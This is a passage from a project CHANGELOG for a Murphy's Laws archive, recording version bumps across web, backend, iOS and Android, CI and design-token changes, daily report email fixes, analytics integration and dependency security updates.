  managers, and system paths) and extend `PATH` so Gradle preBuild succeeds in
  Android Studio when the IDE shell omits Node. Bump Android Gradle Plugin, KSP,
  and Gradle wrapper for current toolchain compatibility. Android bumped to
  `1.2.7`; root to `2.6.75`.

- Apply pointer category picks immediately while keyboard navigation applies on
  Enter, preserve the current category on Clear even before category options
  load, discard stale category responses after navigation, route cross-category
  searches to the selected category or Browse, and keep mobile filter actions
  side by side. Web bumped to `3.4.21`; root to `2.6.74`.

- Correct the README footer's incomplete acknowledgement sentence. Root bumped to `2.6.73`.

- Buffer retried MCP Registry responses before parsing them. Root bumped to
  `2.6.72`.

- Retry bounded MCP Registry reads after transient failures. Root bumped to
  `2.6.71`.

- Use npm 11.5.1 for OIDC trusted publishing and avoid coalescing pending MCP
  releases. Root bumped to `2.6.70`.

- Resolve CodeQL findings by limiting workflow tokens, removing shell-command
  interpolation, and constructing user-visible HTML with DOM APIs. Web bumped
  to `3.4.19`; root to `2.6.67`.

- Parse the Novus script fixture with the DOM parser instead of a regular
  expression so CodeQL's HTML-filtering rule cannot be bypassed by tag spacing.
  Web bumped to `3.4.20`; root to `2.6.68`.

- Daily report HTML: long label cells use a fixed 38% column with normal word
  breaks (avoids Gmail letter-stacking on `MAIN DROPLET`); section bullets render
  as full-width list lines so they do not inherit wide label columns. Backend
  bumped to `2.3.32`; root to `2.6.62`.

- Wrap daily report HTML at MIME tag boundaries so Postfix line folding does not
  break tags (for example `<td`) in Gmail; fold by UTF-8 byte length at `>` or
  whitespace without splitting entities. Backend bumped to `2.3.28`; root to
  `2.6.58`.

### Changed

- Shrink-to-fit daily report table label columns (`width:1%`, `nowrap`) so value
  cells use remaining width; long labels wrap below 360px. Backend bumped to
  `2.3.30`; root to `2.6.60`.

- Restyle the daily operational email HTML and plain-text parts to match the
  table-based design spec (640px card, glance glyphs, callouts, cost sub-headings),
  and use `!` for attention in HTML to match plain-text `[!]`. See
  `docs/superpowers/specs/2026-10-11-daily-report-email-design.md`. Backend bumped
  to `2.3.26`; root to `2.6.56`.
- Reserve vulnerability scan checkmarks for clean scans; show warning callouts when
  `totalIssues` is non-zero.

- Tag `--test-email` subjects with a UTC timestamp and send an automatic template
  smoke email after deploy when `render-daily-report.ts` changes and
  `DAILY_REPORT_TEST_RECIPIENT` is configured in GitHub Actions.

- Render the consolidated daily operational email through a TypeScript MIME
  renderer with matching HTML and plain-text parts, structured JSON report
  producers, restored log detail rows, and a `--test-email` mode that sends only
  when `DAILY_REPORT_TEST_RECIPIENT` is set. Backend bumped to `2.3.24`; root to
  `2.6.54`.
- Harden the daily email renderer with PM2 API status in the summary, stale
  backup warnings, preserved `systemctl` output, richer vulnerability JSON, and
  sudo-safe `--test-email` documentation.
- Allowlist operational email inline CSS in the design conformance gate.
- Apply summary tone colors to section rows in daily email HTML, align the
  vulnerability test fixture, and use live PM2 status in `--test-email` when
  available.
- Require per-provider billing verification before marking infrastructure
  inventory verified; align cost report UNVERIFIED copy with mixed providers.
- Store verified infrastructure inventory under `/etc/murphys-laws/` (default
  `INVENTORY_FILE`) so deploy rsync does not delete it; migrate legacy path on
  deploy.
  Backend bumped to `2.3.23`; root to `2.6.53`.
- Documented Network Solutions as the murphys-laws.com registrar in the
  infrastructure inventory example, including amortized multi-year domain costs.
  Backend bumped to `2.3.21`; root to `2.6.51`.
- Retired n8n automation entirely: removed the second droplet from cost reports,
  inventory, backup/DR runbooks, server maintenance, and health-check docs.
  Backend bumped to `2.3.20`; root to `2.6.50`.
- Corrected remaining single-host wording in deploy monitoring and backup-test docs.
- Reworked monthly cost optimization reporting to use 30-day operational metrics,
  explicit capacity decisions, and no automatic consolidation or downsizing
  recommendations. Extended performance tracking, hardened backup integrity checks,
  and aligned deployment monitoring docs. Backend bumped to `2.3.19`; root to `2.6.49`.
- Fixed daily metrics awk invocation, per-sample PM2 headroom checks, n8n peak
  file selection, and swap vmstat counters (`pswpin`/`pswpout`).
- Read PM2 memory limits from live process config, document n8n collector install,
  and add n8n capacity section to the monthly cost report.
- Allow n8n optional API probes and document repo checkout on the n8n droplet for
  capacity analysis.
- Preserve empty n8n probe URLs, improve bc ratio precision, and run capacity
  analysis with the repo-pinned tsx binary. Backend bumped to `2.3.19`; root to `2.6.49`.

### Added
- Article pages (Origin Story, Real-Life Examples, Murphy's Law vs Sod's Law, the
  work and project-management articles, and the themed examples pages) now show a
  row of archive buttons under the title and three vote-able laws from the matching
  category after the article, so readers who land on an article have a next step
  into the archive. Clicks are reported to Pendo as `article_cta_clicked`. Origin
  Story lists its archive links before its outside citations, external links in
  site content open in a new tab, the Sod's Law explainer links straight to the
  original and office laws, and article links use the canonical
  `murphys-computer-laws` category slug.
- Added the build-time root-package version to the web footer. Web bumped to
  `3.4.18`; root to `2.6.40`.
- Added the canonical agent guide, policy and support documents, an LLM index,
  and a design-system showcase that references the authoritative web tokens.
  Root bumped to `2.6.37`.
- The web app now loads the Novus by Pendo agent and initializes it once per page
  load with an anonymous visitor, enabling product analytics and in-app guides.
  Both loading and initialization are limited to the canonical production host, so
  local, preview, Playwright and Lighthouse runs never download or start it.
  Recorded URLs keep only the `category_id`, `sort`, `order` and `page` query
  parameters, so visitor-typed search text (`q`, `attribution`) is never sent.
  Web bumped to `3.4.11`; root to `2.6.13`.
- Pendo Track Events for archive search, voting, sharing, favorites, calculator
  results, law submissions, exports, PWA install prompts, and theme changes, so
  product analytics can see the interactions that page views and clicks miss.
  Events go through a guarded `pendo.track()` helper that does nothing until the
  Pendo agent is loaded.
- Hardened archive discovery and release quality with FTS relevance search,
  duplicate-similarity scoring, reviewed editorial metadata, richer static
  rendering and canonical routing, accessibility fixes, production-only
  telemetry, and automated smoke, budget, audit, and Lighthouse gates. Backend
  bumped to `2.3.0`; web to `3.4.0`; SDK to `0.2.0`; CLI to `0.1.1`; MCP to
  `1.2.2`; iOS to `1.2.2` / build `18`; Android to `1.2.3` / versionCode `10`;
  root to `2.6.0`.

### Changed
- Added an expiring, reviewed allowlist for high and critical full-audit
  advisories, enforced before push and in CI. The shared privacy policy is now
  the sole canonical source, and project guidance reflects actual validation
  behavior. Root bumped to `2.6.38`.
- Renamed the canonical agent guide to `AGENTS.md` so supported coding agents
  discover it automatically. Root bumped to `2.6.39`.
- Deployment health checks now use bounded retries for local API endpoints and
  report the final HTTP status and response body if an endpoint is still
  unavailable. Root bumped to `2.6.36`; backend to `2.3.10`.
- Raised backend and web coverage gates to 100% for statements, branches,
  functions, and lines, with tests covering all tracked runtime paths. Web CI now
  runs the coverage command, and backend coverage includes both production and
  development logo-path branches. Root bumped to `2.6.34`; backend to `2.3.8`;
  web to `3.4.17`.
- Enforced coverage thresholds locally and in CI for the Node packages, iOS, and Android,
  and require applicable CI checks before pull requests can merge. Root bumped to `2.6.30`;
  SDK to `0.2.1`; CLI to `0.1.2`; MCP to `1.2.5`; iOS to `1.2.5` / build `21`; and Android
  to `1.2.6` / versionCode `13`.
- Documented the complete public API contract in OpenAPI, including vote
  creation and removal, submitter search, Open Graph images, current
  submission rate limits, and rate-limit error responses. The frontend API
  reference now matches the published contract.
  Backend bumped to `2.3.7`; web to `3.4.16`; iOS to `1.2.4` / build `20`;
  Android to `1.2.5` / versionCode `12`; root to `2.6.29`.
- Added a dedicated TypeScript project for Playwright E2E tests, so Node and
  Playwright types are checked alongside the web application. Web bumped to
  `3.4.14`; root to `2.6.22`.
- Re-enabled the repository's pre-commit and commit-message safeguards. Root bumped
  to `2.6.21`.
- Refreshed the project checklist to reflect shipped submission, category, calculator FAQ,
  comparison, and examples content. Root bumped to `2.6.15`.
- Android CI now enables KVM acceleration, caches Gradle state, builds only
  required debug artifacts, cancels superseded runs, and enforces a 30-minute
  timeout. Root bumped to `2.6.6`.
- Aligned the web, iOS, and Android implementations with the authoritative
  cross-platform design system, added generated platform tokens and canonical
  components, and enforced the no-React/no-inline-CSS contract in source and
  generated web output. Backend bumped to `2.3.1`; web to `3.4.3`; iOS to
  `1.2.3` / build `19`; Android to `1.2.4` / versionCode `11`; root to `2.6.3`.

### Fixed
- Removed the retired n8n droplet from the monthly backup reminder and aligned
  restore checks with the database and environment backups that are actually
  created. Backend bumped to `2.3.11`; root to `2.6.41`.
- Ensured the manual deployment script installs the updated backup restore
  checker. Backend bumped to `2.3.12`; root to `2.6.42`.
- Decoded escaped Android SDK paths from `local.properties`, so Windows installations
  run local Android coverage when the SDK is available. Root bumped to `2.6.33`.
- Gave each required CI gate a unique status-check name so branch protection recognizes
  successful workflows. Root bumped to `2.6.32`.
- Kept design-system validation compatible with selective CI filters, made required
  CI gates fail closed when path detection fails, and skip local Android coverage only
  when no usable SDK is configured. Root bumped to `2.6.31`.
- The first-visit "Ready for Offline" notice now slides away and is removed about
  5 seconds after it appears, instead of staying on screen and covering page content
  until dismissed. Its Got it button, and the install prompt's buttons, also work
  when browser translation wraps their labels. Web bumped to `3.4.13`; root to
  `2.6.20`.
- Updated the MCP TypeScript SDK to resolve a high-severity OAuth credential
  forwarding vulnerability. MCP bumped to `1.2.4`.
- Production deployments now synchronize a stale PM2 daemon with the installed
  CLI before querying its process metadata. Root bumped to `2.6.19`.
- Production deployments now install dependencies from a committed backend lockfile,
  preventing stale server-side dependency trees from breaking npm installs. Root bumped
  to `2.6.18`.
- Production deployments now provision PM2 for a newly installed Node runtime.
  Root bumped to `2.6.17`.
- Production deployments now install the Node version pinned in `.nvmrc` when it
  is absent from NVM. Root bumped to `2.6.16`.
- Sorting browse or category results no longer reports the reload as a new search
  when it supersedes an in-flight search. Web bumped to `3.4.12`; root to
  `2.6.14`.
- Buttered Toast calculator formulas now scale to the available card width without horizontal scrolling. Web
  bumped to `3.4.8`; root to `2.6.10`.
- Legacy calculator URLs now permanently redirect to their canonical calculator pages
  instead of returning a static 404. Root bumped to `2.6.9`.
- Archive routes now preserve backend rendering for newly published laws and
  categories, return real 404s for unknown paths, and keep canonical category
  slugs aligned across generated pages, UI links, API documentation, and AI
  discovery files. Backend bumped to `2.3.2`; web to `3.4.7`; root to `2.6.8`.
- Dark-mode autocomplete matches now use the highlight foreground token, so
  matched text remains high-contrast on the yellow highlight surface. Web
  bumped to `3.4.6`; root to `2.6.7`.
- Updated service workers now remain waiting until the user chooses Refresh,
  and offline-readiness notifications appear only after the initial
  installation. Web bumped to `3.4.5`; root to `2.6.5`.
- Unlisted same-origin API routes now bypass service-worker Cache Storage, so
  dynamic responses such as advanced-search submitters cannot become
  indefinitely stale. Web bumped to `3.4.4`; root to `2.6.4`.
- Service-worker cache revisions now hash all generated deployable content, so
  content-only SSG deployments install a fresh cache instead of retaining
  stale HTML under an unchanged URL-derived revision. Only the application
  shell and static assets are precached; generated pages use network-first
  runtime caching.
- Static 404 and offline pages now load a generated copy of the authoritative
  design tokens, keeping their external fallback stylesheet fully styled in
  production builds without inline CSS.
- CTA labels now stay on one line, keeping text and icons side by side across
  desktop and mobile layouts. Web bumped to `3.4.2`; root to `2.6.2`.
- Pinned iOS CI to the macOS 15 runner that provides Xcode 16.4, and stabilized
  homepage loading so the Daily Law updates inside reserved space without
  shifting the rest of the page. Web bumped to `3.4.1`; root to `2.6.1`.
- Updated `typescript-eslint` and dependency overrides for `ejs`, `js-yaml`,
  `postcss`, and `brace-expansion` to clear newly published high-severity
  development-tooling advisories.
- Updated `markdownlint-cli2` and `sharp` to clear newly published
  high-severity vulnerabilities in their transitive dependencies.
- Updated security dependencies to remove all high-severity npm audit findings.
  Backend bumped to `2.2.1`; root bumped to `2.5.12`.
- Accessibility E2E scans now wait for the asynchronously loaded stylesheet
  before checking contrast, avoiding false positives from browser-default
  button styles.
- Sentry now drops native browser fetch timeout and cancellation messages
  (`signal timed out` and `The user aborted a request.`) at `beforeSend`.
  These originate from the app's 10-second `AbortSignal.timeout` and browser
  navigation/unload, not application exceptions. Web bumped to `3.3.7`; root
  to `2.5.11`.
- Sentry now drops the three cross-browser fetch transport rejections at
  `beforeSend` - `Failed to fetch` (Chrome / Edge),
  `NetworkError when attempting to fetch resource.` (Firefox), and `Load failed`
  (Safari). These come from disconnected clients (offline mobile, captive
  portals, dropped cell signal), not application bugs; views like
  `category-detail.ts` that catch fetch errors and call
  `Sentry.captureException` were flooding the dashboard with user-connectivity
  noise. Web bumped to `3.3.6`; root to `2.5.10`.

### Changed
- Refreshed `package-lock.json` to clear all 8 outstanding `npm audit`
  advisories (2 high + 6 moderate). `npm update` re-resolved
  `fast-uri` to `3.1.2` (via `@modelcontextprotocol/sdk` -> `ajv@8.20.0`) and
  `@babel/plugin-transform-modules-systemjs` to `7.29.7` (via
  `vite-plugin-pwa` -> `workbox-build@7.4.1` -> `@babel/preset-env@7.29.7`);
  follow-on `npm audit fix` cleared the remaining moderates (`qs`, `ws`,
  `hono`, `brace-expansion`, `ip-address`, `express-rate-limit`). Lockfile-only
  change; no `package.json` edits. Root bumped to `2.5.9`.

### Fixed
- `isFetchTransportError` now treats `DOMException` with name `TimeoutError`
  (and `AbortError`) as a transport error, so `fetchSuggestions` no longer
  forwards stalled autocomplete requests to Sentry after the 10-second
  `AbortSignal.timeout` fires. Also accepts `DOMException` directly because
  jsdom and some older runtimes don't extend `Error`. Web bumped to `3.3.5`;
  root to `2.5.8`.
- API fetches now abort after 10 seconds via `AbortSignal.timeout`, so a stalled
  backend fails fast instead of letting Firefox hang for ~60 s. Voting and
  submission timeouts surface as "The request timed out. Please try again."
  rather than the generic network error. Web bumped to `3.3.4`; root to `2.5.7`.
- Law-list cards now use the same elevated card shadow, border, and row padding
  scale as other archive cards, so Browse widgets no longer look visually flatter
  than neighboring card surfaces. Web bumped to `3.3.3`; root to `2.5.4`.
- Forced PostCSS resolution to `8.5.12` so Vite and Stylelint no longer pull in
  the vulnerable `postcss <8.5.10` dev-tooling copy flagged by `npm audit`.
  Root bumped to `2.5.3`.

### Added
- Growth follow-up surfaces for the archive: new internal-link modules connect
  laws, categories, calculators, hubs, and examples; calculators now use stable
  shareable state helpers, scenario links, and FAQ structured data; submissions
  now show good-law examples, duplicate candidates, and post-submit next steps;
  new SEO hubs cover best laws, funny laws, work, technology, and Murphy's Law
  vs. Sod's Law; examples now have work, travel, technology, and everyday-life
  subpages; daily-law distribution links expose RSS/Atom and the Law of the Day
  API; and backend API additions expose duplicate checks and related categories
  for discovery loops. Backend bumped to `2.2.0`; web bumped to `3.3.0`; iOS
  app bumped to `1.2.0` / build `16`; Android app bumped to `1.2.0` /
  versionCode `7`; root to `2.5.0`.
- Optional dead-man-switch ping in `backend/scripts/health-monitor.sh`. The script now sources `/etc/default/health-monitor` (root-owned, mode 600, never committed) and pings `HEALTHCHECKS_PING_URL` after every successful health check, including the post-restart recovery path. With nothing configured the script behaves identically, so dev environments are unaffected. This closes the structural gap where the on-box health monitor cannot alert when the box itself (or its Postfix relay) is dead: Healthchecks.io alarms when pings stop arriving. Setup procedure and alert-ladder semantics documented in [shared/docs/SERVER_MAINTENANCE.md](shared/docs/SERVER_MAINTENANCE.md). Backend bumped to `2.1.1`; root to `2.4.37`.
- Work Sans variable font bundled in the Android app for visual parity with web. [android/app/src/main/res/font/work_sans_variable.ttf](android/app/src/main/res/font/work_sans_variable.ttf) (~360 KB, single VF covers all weights via the `wght` axis), wrapped by a hand-authored `WorkSans` `FontFamily` in [android/app/src/main/java/com/murphyslaws/ui/theme/WorkSans.kt](android/app/src/main/java/com/murphyslaws/ui/theme/WorkSans.kt). The FontFamily registers the variable font at four weight slots (Normal 400, Medium 500, SemiBold 600, Bold 700) with `FontVariation.Settings(FontVariation.weight(...))` so Compose's typography system resolves `.weight(...)` requests to the correct axis position. Requires API 26+, which matches the app's `minSdk`. [shared/design-tokens/export-android-tokens.ts](shared/design-tokens/export-android-tokens.ts) now emits `fontFamily = WorkSans` for every `DS.Typography.<level>`, replacing the `FontFamily.Default` (Roboto) placeholder from PR Android-1. PR Android-3 (final phase) of the design-tokens-mobile rollout. Bundling a new font is user-visible, so Android app bumped MINOR to `1.1.0` / versionCode `4`; root to `2.4.23`.

### Changed
- Android now targets SDK 37, uses the latest Gradle, Kotlin, Compose, Hilt,
  Navigation, serialization, and test dependencies, and keeps resource
  packaging excludes aligned with the shipped license files. Android app
  bumped to `1.2.2` / versionCode `9`; root to `2.5.6`.
- Documented that law-list card widgets share the elevated section-card surface
  while keeping flush bodies for full-width row dividers. Root bumped to `2.5.5`.
- Web card surfaces now use a canonical card shell and variant class system
  across section widgets, law-list widgets, category cards, content pages,
  empty states, and law detail runtime/SSG output. Legacy class names remain as
  compatibility aliases while the CSS now scopes list, content, section, empty,
  and category card behavior through explicit variants. Web bumped to `3.3.2`;
  root to `2.5.2`.
- Web archive UI polish now formats homepage proof points and Daily Law
  distribution links as design-system chips, removes the extra Trending /
  Recently Added wrapper heading, aligns law-list card dividers with other
  cards, shows a fallback when related laws are empty, shortens the technology
  hub intro to avoid clipping, and falls back to readable calculator formulas
  when MathJax is unavailable. Web bumped to `3.3.1`; iOS app bumped to
  `1.2.1` / build `17`; Android app bumped to `1.2.1` / versionCode `8`;
  root to `2.5.1`.
- Web site audit surfaces now render useful static content for core internal
  routes, including homepage, developers, favorites, submit, calculators,
  categories, and law detail pages. The archive experience now has richer law
  detail context, grouped category hubs, stronger origin/examples content,
  canonical calculator structured data, and privacy-safe product metrics.
  Web bumped to `3.2.13`; iOS app bumped to `1.1.11` / build `15`;
  Android app bumped to `1.1.2` / versionCode `6`; root to `2.4.38`.
- iOS law cards now keep footer controls aligned and include a share action in
  the vote row instead of a category pill. iOS app bumped to `1.1.10` / build
  `14`; root to `2.4.36`.
- iOS submit-law category selection now uses the same category row treatment as
  browsing and filters. iOS app bumped to `1.1.7` / build `11`; root to
  `2.4.33`.
- iOS category browsing and filter selection now use consistent list rows instead
  of mixed grid and form layouts. iOS app bumped to `1.1.5` / build `9`;
  root to `2.4.31`.
- iOS cleanup removes Codex-generated documentation artifacts, moves law integration
  coverage into the unit test target, and updates SwiftUI change handlers for iOS 17.
  iOS app bumped to `1.1.4` / build `8`; root to `2.4.30`.
- Web, iOS, and Android now share the same design-system tokens for social brand colors,
  risk colors, tooltip colors, links, surfaces, spacing, radii, and typography. Remaining
  non-token values are documented in `web/DESIGN.md` as platform or asset exceptions.
- Design-token tests now live alongside the moved tooling in `shared/design-tokens/` and run through the root `design:check` command.
- Design-token tooling moved from `web/scripts/` to `shared/design-tokens/`, with root-level `npm run design:*` commands as the single cross-platform command surface. `web/package.json` no longer exposes duplicate design-token scripts. Root bumped to `2.4.24`.
- Backend, CLI, MCP, and SDK CI now run on pull requests and `main` pushes only, avoiding duplicate `test` jobs when a feature branch with an open PR is updated.
- Android screens now consume `DS.Color.*` for vote thumbs and markdown link colour: vote-up `Color(0xFF10b981)` -> `DS.Color.success`, vote-down `Color(0xFFef4444)` -> `DS.Color.error` across [SearchScreen.kt](android/app/src/main/java/com/murphyslaws/presentation/search/SearchScreen.kt), [LawDetailScreen.kt](android/app/src/main/java/com/murphyslaws/presentation/lawdetail/LawDetailScreen.kt), [HomeScreen.kt](android/app/src/main/java/com/murphyslaws/presentation/home/HomeScreen.kt), [LawListCard.kt](android/app/src/main/java/com/murphyslaws/presentation/components/LawListCard.kt); markdown links now use `DS.Color.btnPrimaryBg` in light mode and `DS.Color.darkLink` in dark mode via [MarkdownParser.kt](android/app/src/main/java/com/murphyslaws/util/MarkdownParser.kt); RiskLevel LOW/HIGH `Color.Green` / `Color.Red` -> `DS.Color.success` / `DS.Color.error` in [RiskLevel.kt](android/app/src/main/java/com/murphyslaws/domain/model/RiskLevel.kt). RiskLevel MEDIUM stays as `Color(0xFFFFA500)` with a comment because no DS token matches the bright friendly orange affordance (DESIGN.md's `orange-text` is the dark-brown calculator-pair foreground, not a chip indicator). Third-party brand colours for the social-share icons (X, Facebook, LinkedIn, Reddit, Email) intentionally stay inline; they aren't part of the Murphy's Laws design system. PR Android-2 of the design-tokens-mobile rollout. Android app bumped to `1.0.2` / versionCode `3`; root to `2.4.22`.

### Added
- Android design-token codegen. New [shared/design-tokens/export-android-tokens.ts](shared/design-tokens/export-android-tokens.ts) (wired as `npm run design:export:android`) reads `shared/DESIGN.md` and emits `Tokens.kt`, day/night `ds_*` color resources, and spacing/radius dimens for Android consumers. Generated outputs stay gitignored and are produced by the `exportDesignTokens` Gradle task before `preBuild`; Android app bumped to `1.0.1` / versionCode `2`; root to `2.4.21`.

### Changed
- Android CI now runs on pull requests and `main` pushes only, avoiding duplicate `build-and-test` jobs when a feature branch with an open PR is updated.
- Android theme now consumes generated DS tokens for Material color and typography slots, replacing the drifted hand-maintained `Color.kt` constants and the previous `Roboto for now` typography placeholder.
- Web CI now runs on pull requests and `main` pushes only, avoiding duplicate `test-and-build` and `e2e-tests` jobs when a feature branch with an open PR is updated. Root bumped to `2.4.20`.
- iOS CI now runs on pull requests and `main` pushes only, avoiding duplicate macOS jobs when a feature branch with an open PR is updated. Root bumped to `2.4.18`.
- iOS skeleton-loading shimmer now consumes `DS.Color.mutedFg` (light + dark from the Asset Catalog) instead of hand-branching on `@Environment(\.colorScheme)` with hardcoded `Color(white:)` greys. [ios/MurphysLaws/Views/Home/SkeletonViews.swift](ios/MurphysLaws/Views/Home/SkeletonViews.swift). The dark-mode swap is now driven by the system trait collection via `Assets.xcassets/DS/muted-fg.colorset`, matching how every other DS color works. PR iOS-2 of the design-tokens-mobile rollout; calculator and vote-thumb surfaces are explicitly out of scope (HIG-idiomatic semantic colors `.green` / `.orange` / `.red` are correct on iOS), and no rank-style surface exists on iOS to migrate yet. iOS app bumped to `1.0.2` / build `3`; root to `2.4.17`.

### Fixed
- Autocomplete suggestions no longer report transient mobile fetch failures to
  Sentry while still failing quietly for users. Web bumped to `3.2.14`; root to
  `2.4.39`.
- iOS skeleton loading placeholders now hide their source shapes under the
  shimmer overlay while preserving circular and rounded silhouettes, preventing
  content bleed during loading states. iOS app bumped to `1.1.9` / build `13`;
  root to `2.4.35`.
- iOS navigation UI tests now wait for category row content on the Categories
  tab, matching the new list layout used by the app. iOS app bumped to `1.1.6`
  / build `10`; root to `2.4.32`.
- iOS CI test builds now compile after the cleanup branch by keeping
  generated Xcode project references in sync and aligning integration tests
  with Swift concurrency isolation.
- Pre-commit now enforces required root, package, iOS, and Android version bumps
  for staged release-bearing changes so ship metadata cannot be missed. Root bumped to `2.4.29`.
- `shared/docs/SERVER_MAINTENANCE.md` corrected to match the live `murphys-main` server: the
  `sudo -i pm2 list` recipe (which fails because pm2 lives in root's nvm and is not on sudo's
  PATH) is replaced with a working `sudo bash -c "exec $(...)"` invocation that resolves the
  binary via glob and survives node version upgrades; the pre-update DB-backup step now calls
  the actual script `/usr/local/bin/backup-murphys.sh` (the doc had a non-existent `-db`
  variant) and references the real DB path `/root/murphys-laws/backend/murphys.db` instead of
  a guessed `/var/lib/...`; OS string bumped to Ubuntu 24.04.4 LTS; "Automated Security
  Updates" section reframed from "install and enable" to "audit existing config" since
  `unattended-upgrades` 2.9.1 is already installed and configured (which is why kernel
  packages auto-install but `Reboot Required` periodically lights up). Root bumped to `2.4.28`.
- Nested iOS project configuration now points `INFOPLIST_FILE` at the app plist
  path that exists relative to that project root.
- iOS test plan wiring now lives in `project.yml`, so XcodeGen regeneration in CI
  preserves the shared scheme's test-discovery settings.
- iOS test discovery stabilized with an explicit test plan
  (`MurphysLaws.xctestplan`) wired into the shared scheme, disabling
  parallel execution so Xcode discovers tests reliably in CI and locally.
- iOS filter-chip removal UI test now uses stable accessibility identifiers for
  the browse filter button and chip remove action.
- iOS navigation UI tests now wait on stable SwiftUI accessibility identifiers for
  filters, submit form fields, and category law rows, reducing CI timing flakiness.
- iOS shared content loading now falls back to top-level bundled resources, matching
  how XcodeGen copies `shared/content` into the app bundle for CI tests.
- iOS navigation UI tests now pass the launch argument the app actually checks for,
  enabling UI test setup during launches.
- iOS deep links now parse the host-based URLs emitted by `DeepLinkBuilder`, and
  `DeepLinkHandler` is injected above `ContentView` so deep-link handling boots at runtime.
- iOS UI tests no longer compile a duplicate app entry point from the UI test
  bundle, avoiding missing app-service symbols in CI.
- iOS README now describes the project as CC0 public-domain content instead of using
  copyright wording.
- iOS project cleanup now uses XcodeGen as the source of truth, removes stale root-level
  Swift duplicates, bundles shared content once, and places app support files in the app
  target so the generated project builds again. iOS app bumped to `1.1.3` / build `7`;
  root to `2.4.27`.
- iOS CI now builds against a generic simulator and selects an available
  iPhone simulator for tests, avoiding failures when the runner image does not
  include a hardcoded simulator name. Simulator selection now extracts the UUID
  field so device names with parentheses do not break the destination.
- iOS category color buckets are distinct again, restoring separate visual
  treatment for slug hash buckets 3 and 6; submit loading now uses a stable
  black scrim in dark mode instead of brightening the page with adaptive
  foreground color. iOS app bumped to `1.1.2` / build `6`; root to `2.4.26`.
- iOS XcodeGen now compiles `MarkdownContentTests.swift` with the unit test target instead of the UI test bundle, avoiding linker failures from `@testable import MurphysLaws` references to app-only content-loading symbols.
- [ios/MurphysLawsTests/CategoryRepositoryTests.swift](ios/MurphysLawsTests/CategoryRepositoryTests.swift) now module-qualifies the remaining explicit `Category` type annotations so the repository tests compile when the Objective-C runtime's `Category` typedef is also visible.
- [ios/MurphysLawsTests/CategoryRepositoryTests.swift](ios/MurphysLawsTests/CategoryRepositoryTests.swift) helper `deduplicateByTitle` now uses module-qualified `MurphysLaws.Category` for its parameter, return, and local types so the file compiles in the test bundle. The C typedef `typedef struct objc_category *Category` from the Objective-C runtime is visible to test files via `@testable import MurphysLaws` (the runtime import is implicit), creating an ambiguous type lookup that production files don't see because `MurphysLaws.Category` wins ambient resolution inside its own module. The previously committed (hand-edited) `project.pbxproj` had silently dropped this file from the test target to dodge the error; once `xcodegen generate` rebuilds the project from `project.yml` the file is included again, surfacing the latent breakage. Call sites elsewhere in the file (`Category(id: ...)` initializers) disambiguate via initializer signature and don't need the qualifier. Credit: P1 surfaced by Codex review on this PR.
- iOS CI now regenerates the Xcode project via XcodeGen before `xcodebuild`. The committed [ios/MurphysLaws.xcodeproj/project.pbxproj](ios/MurphysLaws.xcodeproj/project.pbxproj) doesn't list the freshly-regenerated `DesignSystem/Tokens.swift` as a source, so `xcodebuild` skipped it and the build failed with `cannot find 'DS' in scope` even after the regen step succeeded. Workflow now installs XcodeGen via `brew install xcodegen` and runs `xcodegen generate` after the design-token regen, rebuilding `project.pbxproj` from `project.yml` so every file under `MurphysLaws/` (including the gitignored generated outputs) is picked up. Drops the now-redundant `if [ -f project.pbxproj ]` gate and the `Skip` branch since the project is always regenerated. Credit: P1 flagged by Codex review on this PR.
- [ios/project.yml](ios/project.yml) cleaned up so XcodeGen runs cleanly: dropped the `info:` block whose `properties:` regenerated `Info.plist` from YAML on every `xcodegen generate` (clobbering the hand-edited `CFBundleShortVersionString` / `CFBundleVersion`), and added a `**/Info.plist` glob exclude on the `MurphysLaws/` source scan. The glob (vs a bare `Info.plist`) is required because there's also a stray scaffolded plist at [ios/MurphysLaws/Repositories/Info.plist](ios/MurphysLaws/Repositories/Info.plist) (likely leftover from an earlier framework-style structure) that XcodeGen would otherwise pick up as a second Copy Bundle Resources entry, surfacing the same `Multiple commands produce ... MurphysLaws.app/Info.plist` build error the bare-name fix was meant to avoid. The hand-authored [ios/MurphysLaws/Info.plist](ios/MurphysLaws/Info.plist) is now the single source of truth, consumed via the existing `INFOPLIST_FILE` setting. Verified locally: regen no longer touches `Info.plist`, version numbers stay at the values the ship skill set, and the regenerated `project.pbxproj` lists both `DesignSystem/Tokens.swift` and `SkeletonViews.swift` as sources with zero references to the stray `Repositories/Info.plist`.
- iOS and Android CI workflows ([.github/workflows/ios-ci.yml](.github/workflows/ios-ci.yml), [.github/workflows/android-ci.yml](.github/workflows/android-ci.yml)) now install Node and run `npm ci` before the platform build so the gitignored design-token outputs (`Tokens.swift` / `Tokens.kt` / colorsets / `colors.xml` / `dimens.xml`) regenerate from `shared/DESIGN.md`. Without this, the iOS build of this PR (the first to reference `DS.Color.*` from app code) failed with `cannot find 'DS' in scope`; the same trap waits for Android in PR Android-1. iOS workflow gains an explicit `Regenerate iOS design tokens` step (`npm run design:export:ios`) before `xcodebuild`; Android relies on the existing `exportDesignTokens` Gradle task wired into `preBuild`, which now finds `npm` on PATH. Path filters expanded to also trigger on `shared/DESIGN.md` and `web/scripts/export-{ios,android}-tokens.ts` so generator changes get validated against the platform builds. Closes the gap exposed when PR iOS-1 (#92) merged with the gitignored-outputs model but before any Swift code consumed `DS`.

### Added
- Work Sans variable font bundled in the iOS app for visual parity with web. [ios/MurphysLaws/Resources/Fonts/WorkSans-VariableFont_wght.ttf](ios/MurphysLaws/Resources/Fonts/WorkSans-VariableFont_wght.ttf) (~360 KB, single VF covers all weights via the `wght` axis), registered via `UIAppFonts` in [Info.plist](ios/MurphysLaws/Info.plist), and shipped through the XcodeGen-managed source tree. [shared/design-tokens/export-ios-tokens.ts](shared/design-tokens/export-ios-tokens.ts) now emits `Font.custom("WorkSans-Regular", size:).weight(...)` for every `DS.Typography.<level>` so SwiftUI picks up the bundled font by its PostScript name. Resolves the placeholder `Font.system(size:)` from PR iOS-1. PR iOS-3 of the design-tokens-mobile rollout. Bundling a new font is a user-visible change, so iOS app bumped MINOR to `1.1.0` / build `4`; root to `2.4.19`.
